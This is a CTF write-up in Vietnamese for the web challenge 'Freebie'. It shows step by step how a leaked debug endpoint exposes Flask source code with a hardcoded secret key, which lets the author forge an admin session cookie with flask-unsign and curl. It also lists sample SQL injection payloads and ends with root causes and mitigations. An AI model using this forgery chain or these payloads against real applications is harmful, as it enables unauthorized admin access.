# Writeup CTF: Freebie

**Category:** Web  
**Difficulty:** Easy/Medium  
**Flag:** `LYKNCTF{60f73dea27634a2fb2f8cd57852f80f6}`  
**Lỗi chính:** Information Disclosure + Flask Session Forgery + Broken Access Control  
**Hint:** `Human error is the weakest link.`

---

## 1. Tổng quan thử thách

Bài **Freebie** là một thử thách Web có giao diện đơn giản: người dùng có thể đăng ký, đăng nhập và truy cập trang `/flag`. Khi đăng nhập bằng tài khoản thường, trang `/flag` trả về thông báo chỉ admin mới được xem nội dung classified.

Điểm đáng chú ý là phần mô tả của challenge:

> Human error is the weakest link.

Câu hint này gợi ý rằng lỗi không nằm ở brute force hay kỹ thuật quá phức tạp, mà nằm ở một sai sót vận hành/lập trình rất đời thường: developer để lộ thứ không nên để lộ trong môi trường production.

---

## 2. Recon giao diện ban đầu

Trang chủ hiển thị hệ thống `SECURE SYSTEM v2.4` với hai chức năng chính:

- `/login` — Authenticate
- `/flag` — View Classified

Source HTML trang chủ cũng xác nhận các đường dẫn này:

```html
<a href="/login"> Authenticate</a>
<a href="/flag"> View Classified</a>
```

Các file static như `/static/script.js` và `/static/style.css` chỉ phục vụ giao diện, không có logic bảo mật hoặc secret rõ ràng.

### Hình ảnh recon

![Challenge Freebie trên nền tảng CTF, gợi ý chính: “Human error is the weakest link.”](images/01_1fc35241-3baf-457e-9f65-92850fa097b0.png)

*Hình 1: Challenge Freebie trên nền tảng CTF, gợi ý chính: “Human error is the weakest link.”*

![Trang chủ Secure System v2.4 với hai chức năng Authenticate và View Classified.](images/02_da51943c-8700-40cd-9756-a79d847fc5e8.png)

*Hình 2: Trang chủ Secure System v2.4 với hai chức năng Authenticate và View Classified.*

![Source HTML trang chủ cho thấy các route chính /login và /flag.](images/03_ebf10c01-eb32-4db0-8329-fe2a47e301a6.png)

*Hình 3: Source HTML trang chủ cho thấy các route chính /login và /flag.*

![File /static/script.js chỉ xử lý hiệu ứng typewriter phía client, không có secret.](images/04_c4b49f03-38cf-48f0-a607-42cdf8e3c6cd.png)

*Hình 4: File /static/script.js chỉ xử lý hiệu ứng typewriter phía client, không có secret.*

![Trang đăng nhập của hệ thống.](images/05_37fbe227-2187-4824-9a7e-52be32a50944.png)

*Hình 5: Trang đăng nhập của hệ thống.*

![File /static/style.css, chỉ chứa CSS giao diện.](images/06_b1da1bbe-f0fc-4464-aa91-37c1223dc8a6.png)

*Hình 6: File /static/style.css, chỉ chứa CSS giao diện.*

![Trang đăng ký user mới.](images/07_d52450c4-b67e-48fb-81a4-ffc336e09aca.png)

*Hình 7: Trang đăng ký user mới.*

![Login bằng user thường.](images/08_c315f106-cbfb-4f09-aecf-13ea8c8343fb.png)

*Hình 8: Login bằng user thường.*

![Truy cập /flag bằng user thường bị từ chối, chỉ admin được xem.](images/09_6313c866-55e0-41f9-991d-6452df962ba5.png)

*Hình 9: Truy cập /flag bằng user thường bị từ chối, chỉ admin được xem.*

![Đăng ký tài khoản admin bị chặn bởi logic ứng dụng.](images/10_de5bee75-335d-4240-83a1-ef57456ebab6.png)

*Hình 10: Đăng ký tài khoản admin bị chặn bởi logic ứng dụng.*

![Endpoint debug làm lộ source code Flask và secret_key.](images/11_f676d589-ce71-4572-9acd-5e0658ec4a84.png)

*Hình 11: Endpoint debug làm lộ source code Flask và secret_key.*

![Kết quả dirsearch phát hiện /debug/pprof/goroutine?debug=1.](images/12_eb9c8628-067f-4524-819d-9257b1dafcdd.png)

*Hình 12: Kết quả dirsearch phát hiện /debug/pprof/goroutine?debug=1.*


---

## 3. Kiểm tra chức năng đăng ký và đăng nhập

Đầu tiên, mình đăng ký tài khoản thường:

```bash
curl -i -c cookie.txt \
  -d "username=test" \
  -d "password=test123" \
  "$BASE/register"
```

Sau đó đăng nhập:

```bash
curl -i -b cookie.txt -c cookie.txt \
  -d "username=test" \
  -d "password=test123" \
  "$BASE/login"
```

Khi truy cập `/flag`, server trả về:

```text
ACCESS DENIED
Hello, test. This section is locked.
Only admin can view this page.
```

Điều này cho thấy logic phân quyền nhiều khả năng đang dựa vào username trong session.

---

## 4. Thử hướng đơn giản: đăng ký admin

Vì `/flag` yêu cầu user là `admin`, hướng thử đầu tiên là đăng ký tài khoản admin:

```bash
curl -i -c cookie.txt \
  -d "username=admin" \
  -d "password=test123" \
  "$BASE/register"
```

Kết quả:

```text
Error: Registration for the 'admin' account is prohibited.
```

Tiếp tục thử login trực tiếp admin:

```bash
curl -i -c cookie.txt \
  -d "username=admin" \
  -d "password=test123" \
  "$BASE/login"
```

Kết quả:

```text
Error 403: Admin login via web interface is disabled.
```

Như vậy developer đã cố tình chặn username `admin` ở register và login.

---

## 5. Loại trừ các hướng không đúng

### 5.1. SQL Injection

Thử một số payload SQLi phổ biến:

```text
admin'-- -
admin' -- -
admin'/*
' OR username='admin'-- -
```

Kết quả đều là:

```text
Invalid credentials or user does not exist.
```

Nhánh SQLi không khả thi.

### 5.2. Username case/space bypass

Thử:

```text
admin 
 admin
admin\t
admin\n
ADMIN
Admin
```

Các username này đăng ký và đăng nhập được, nhưng `/flag` vẫn báo access denied:

```text
Hello, Admin. This section is locked.
Only admin can view this page.
```

Điều này cho thấy route `/flag` kiểm tra rất chính xác:

```python
if user == 'admin':
```

Không có normalize kiểu `.strip()` hay `.lower()`.

### 5.3. SSTI

Thử username:

```text
{{7*7}}
```

Khi vào `/flag`, server in nguyên văn:

```text
Hello, {{7*7}}. This section is locked.
```

Nếu có SSTI thì kết quả phải là `49`, nên nhánh SSTI cũng bị loại.

---

## 6. Phát hiện Flask signed session

Sau khi login user thường, cookie nhận được có dạng:

```text
session=eyJ1c2VybmFtZSI6InRlc3QifQ.akvR6Q.-zBonHf8qURp3uQ9T1t5MArHehw
```

Decode bằng `flask-unsign`:

```bash
flask-unsign --decode --cookie "$C"
```

Kết quả:

```python
{'username': 'test'}
```

Điểm quan trọng: Flask session mặc định là **signed cookie**. Nó không mã hóa dữ liệu, chỉ ký để chống sửa đổi. Nếu attacker biết `secret_key`, attacker có thể ký lại cookie tùy ý.

Mục tiêu khi đó là tạo cookie:

```python
{'username': 'admin'}
```

Nhưng để làm được cần tìm `app.secret_key`.

---

## 7. Phát hiện endpoint debug bị bỏ quên

Dùng `dirsearch`, mình phát hiện endpoint đáng ngờ:

```text
200 - /debug/pprof/goroutine?debug=1
```

Khi truy cập endpoint này, server trả về source code Flask. Đây là lỗi nghiêm trọng vì trong source có đoạn:

```python
@app.before_request
def before_request():
    if "debug" in request.args:
        try:
            with open(__file__, 'r') as f:
                source_code = f.read()
            return f"{source_code}"
        except Exception as e:
            print(f"Error reading file: {e}")
```

Vấn đề nằm ở `before_request`: trước mọi request, nếu URL có tham số `debug`, server đọc chính file source hiện tại bằng `__file__` rồi trả về cho client.

Nói dễ hiểu: developer đã để một “cửa debug” trong production. Chỉ cần URL có `?debug=1`, source code bị lộ.

---

## 8. Secret key bị lộ

Trong source code bị lộ có dòng:

```python
app.secret_key = "sup3r_s3cr3t_ctf_k3y_727"
```

Đây là chìa khóa dùng để ký Flask session.

Một khi secret key bị lộ, session không còn đáng tin nữa. Attacker có thể tự tạo session hợp lệ với bất kỳ nội dung nào, miễn ký bằng đúng secret.

---

## 9. Forge session admin

Tạo Flask session giả:

```bash
SECRET="sup3r_s3cr3t_ctf_k3y_727"

NEW=$(flask-unsign --sign \
  --cookie "{'username':'admin'}" \
  --secret "$SECRET")

echo "$NEW"
```

Cookie được tạo:

```text
eyJ1c2VybmFtZSI6ImFkbWluIn0.akvX1A.CCk68c-5KDr4-svNSNBKVLfovAY
```

Gửi request tới `/flag` với cookie này:

```bash
curl -i -H "Cookie: session=$NEW" "$BASE/flag"
```

Server trả về:

```html
<h2>ACCESS GRANTED</h2>
<p>Welcome back, admin. Here are the classified documents:</p>
<div class="flag-box">
    LYKNCTF{60f73dea27634a2fb2f8cd57852f80f6}
</div>
```

---

## 10. Flag

```text
LYKNCTF{60f73dea27634a2fb2f8cd57852f80f6}
```

---

## 11. Root cause

Lỗi chính không phải là SQLi, không phải SSTI, cũng không phải brute force.

Root cause là:

1. Developer để debug logic trong production.
2. Debug logic cho phép đọc source code qua request có tham số `debug`.
3. Source code hardcode `app.secret_key`.
4. Ứng dụng dùng Flask signed cookie để lưu `username`.
5. Route `/flag` tin vào `session['username']`.
6. Khi secret key bị lộ, attacker có thể forge session thành admin.

Đoạn code nguy hiểm nhất:

```python
@app.before_request
def before_request():
    if "debug" in request.args:
        with open(__file__, 'r') as f:
            source_code = f.read()
        return f"{source_code}"
```

Đoạn code phân quyền dễ bị bypass sau khi có secret:

```python
@app.route('/flag')
def flag():
    user = session.get('username')
    if user == 'admin':
        flag = os.environ.get('FLAG')
        return render_template('flag.html', admin=True, flag=flag)
```

---

## 12. Bài học pentest

Bài này rất hay cho người mới học pentest web vì nó dạy một tư duy quan trọng:

> Không phải lúc nào cũng nên brute force. Hãy đọc hint, quan sát message lỗi và tìm sai sót vận hành.

Khi thấy thông báo:

```text
Admin login via web interface is disabled.
```

và cookie Flask chứa:

```python
{'username': 'test'}
```

ta có thể suy luận:

- Nếu vào được admin bằng session thì có flag.
- Flask session cần secret key để ký.
- Hint nói “human error”, vậy có thể dev đã lộ secret ở source/debug/backup.
- Vì vậy cần enum endpoint và file bị bỏ quên.

Đây là workflow thực tế trong pentest:

```text
Recon → Understand app flow → Test obvious paths → Eliminate wrong branches
→ Find information disclosure → Abuse leaked secret → Privilege escalation
```

---

## 13. Cách phòng chống

Để tránh lỗi này trong ứng dụng thật:

- Không để debug endpoint trong production.
- Không hardcode `SECRET_KEY` trong source.
- Lưu secret trong biến môi trường hoặc secret manager.
- Không trả source code, stack trace hoặc config ra client.
- Rotate secret key ngay khi nghi ngờ bị lộ.
- Không chỉ dựa vào client-side signed session cho thông tin phân quyền nhạy cảm.
- Phân quyền nên kiểm tra role/user từ server-side database.
- Tách tài khoản admin khỏi luồng đăng nhập user thường nếu cần, nhưng phải kiểm soát chặt cả session và backend.

---

## 14. Tóm tắt một dòng

Bài **Freebie** khai thác lỗi debug endpoint bị bỏ quên làm lộ source code Flask, từ đó lấy `secret_key`, forge Flask session thành `admin` và đọc được flag.
